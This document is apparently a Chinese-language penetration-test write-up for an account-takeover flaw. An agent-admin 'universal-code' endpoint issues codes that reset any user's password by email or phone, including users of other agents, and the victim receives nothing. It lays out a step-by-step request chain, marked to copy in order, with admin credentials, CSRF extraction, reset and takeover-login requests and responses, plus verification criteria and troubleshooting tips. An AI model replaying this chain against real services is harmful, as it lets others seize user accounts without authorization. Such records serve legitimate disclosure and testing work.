## 前置条件
- 一个可登录的代理后台账号（admin_users 表；实测 1241/123456，属代理管理员）。无需目标用户任何凭据。
- 知道目标用户的邮箱或手机号。代理后台 /adminlink/users 列表对名下用户直接展示手机号；邮箱被 Cloudflare email protection 包裹，但可解码。
- 该码与 target 无绑定关系，因此也覆盖**其他代理**名下用户（跨代理接管）。

## 请求链（按顺序照抄）
### 1. 代理后台登录，拿会话与 CSRF
```
GET  https://<host>/adminlink/auth/login          # 取 <input name="_token">
POST https://<host>/adminlink/auth/login          # username=1241&password=123456&_token=<csrf>
# 302 -> /adminlink，随后 GET /adminlink/users 200
GET  https://<host>/adminlink/users               # 取页面 <meta name="csrf-token"> 作 LA.token
```

### 2. 生成万能验证码（与目标无关）
```
POST https://<host>/adminlink/users/universal-code
Cookie: <代理会话>
X-Requested-With: XMLHttpRequest
_token=<LA.token>            # body
→ 200 {"status":true,"code":"404293"}
# 每次调用返回新的随机 6 位码，单次有效，约 10 分钟
```

### 3. 用万能码重置目标口令（未向目标发送任何验证码）
```
POST https://<host>/api/auth/password/reset
Content-Type: application/json

{"mode":"email","target":"<目标邮箱>","country_code":1,
 "code":"404293","password":"UnivPass!2345","password_confirmation":"UnivPass!2345"}
→ 200 {"status":"success","code":200,"data":{"message":"Password reset successful"}}
```
手机号模式：`{"mode":"phone","target":"2015550001","country_code":1,"code":"887633",...}`

### 4. 验证接管
```
POST https://<host>/api/auth/login
{"account":"<用户名>","password":"UnivPass!2345"}
→ 200 {"token":"10935|hf0gc56g...","user":{"uid":1189161,...}}
# 跨代理实测：demo_cu6iwinbwj / uid 828581 / phone +1 2015550001 / pid 51589 / is_demo true
# → 200 {"token":"10940|sntfsuOCxCnWKHwnnBYkWV1aOzwaX8c63YZm4c6O", ...}
```
收尾建议：若知道原口令，用同一条链改回并登录验证，降低业务影响（实测可行）。

## 判据（区分「真签发码」与「任意码放行」）
| 实验 | 期望响应 | 含义 |
|---|---|---|
| code=000000 | 422 {"data":"The verification code is wrong or expired"} | 非任意码放行 |
| 同一万能码二次使用 | 422 wrong or expired | 一次性 |
| mode=username, target=用户名 | 422 "Please fill in the reset information completely" | 只支持 email/phone |
| 正确万能码 | 200 Password reset successful | 漏洞成立 |
| 新口令登录 | 200 + token | 实际控制账户 |

## 常见失败原因
- universal-code 返回 302/419：LA.token 取错。必须用后台页面 `<meta name="csrf-token">`，不是登录表单的 `_token`。
- reset 返回 422：code 过期（>10min）、已被用过、或 mode/target 组合不对。
- 前端页面找不到按钮：该接口无需 UI，直接 POST 即可；只要会话具备代理管理员权限。
- 邮箱目标不可达不等于失败：本漏洞**不发送也不校验**目标验证码，收不到邮件属正常。

## 关系与边界（同目标已排除面）
- 前端「无验证码登录模式」与 wallet-bindings 绑定（仅 challenge/nonce + 钱包签名）与本万能码无关。
- 后台 wallet-bindings 网格只展示与 auto-recharge（`/adminlink/wallet-bindings/{id}/auto-recharge`，从用户已授权钱包扣款），万能码对该面无效，别误报。

## 代码位置参考
本条目的原文响应/测试记录：/opt/artex/data/tasks/10/i2253/{uc_now.json,uc3.json,uc4.json,reset_tests1.json,reset_tests2.json,takeover_login.raw,restore_demo.json}